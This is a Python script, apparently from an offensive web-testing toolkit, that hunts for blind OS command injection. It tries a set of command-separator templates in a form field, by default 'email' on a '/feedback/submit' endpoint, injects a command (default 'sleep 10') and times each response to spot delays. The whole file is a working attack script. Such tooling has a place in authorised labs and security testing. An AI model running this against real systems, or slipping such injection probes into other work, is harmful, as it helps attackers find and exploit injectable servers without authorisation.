#!/usr/bin/env python3
import argparse
import time

from ..client import base_parser
from . import vectors


def main() -> None:
    ap = argparse.ArgumentParser(parents=[base_parser()])
    ap.add_argument("--path", default="/feedback/submit")
    ap.add_argument("--param", default="email")
    ap.add_argument("--base", default="x")
    ap.add_argument("--cmd", default="sleep 10")
    ap.add_argument("--body", default="csrf=CSRF&name=x&email=x&subject=x&message=x")
    args = ap.parse_args()
    for template in vectors.SEPARATORS:
        value = vectors.inject(args.base, template, args.cmd)
        start = time.perf_counter()
        resp = vectors.send(args.url, args.path, args.param, value, body=args.body, session=args.session)
        elapsed = time.perf_counter() - start
        print(f"{elapsed:6.2f}s  [{resp.status_code}]  {template!r}  ->  {value!r}")


if __name__ == "__main__":
    main()
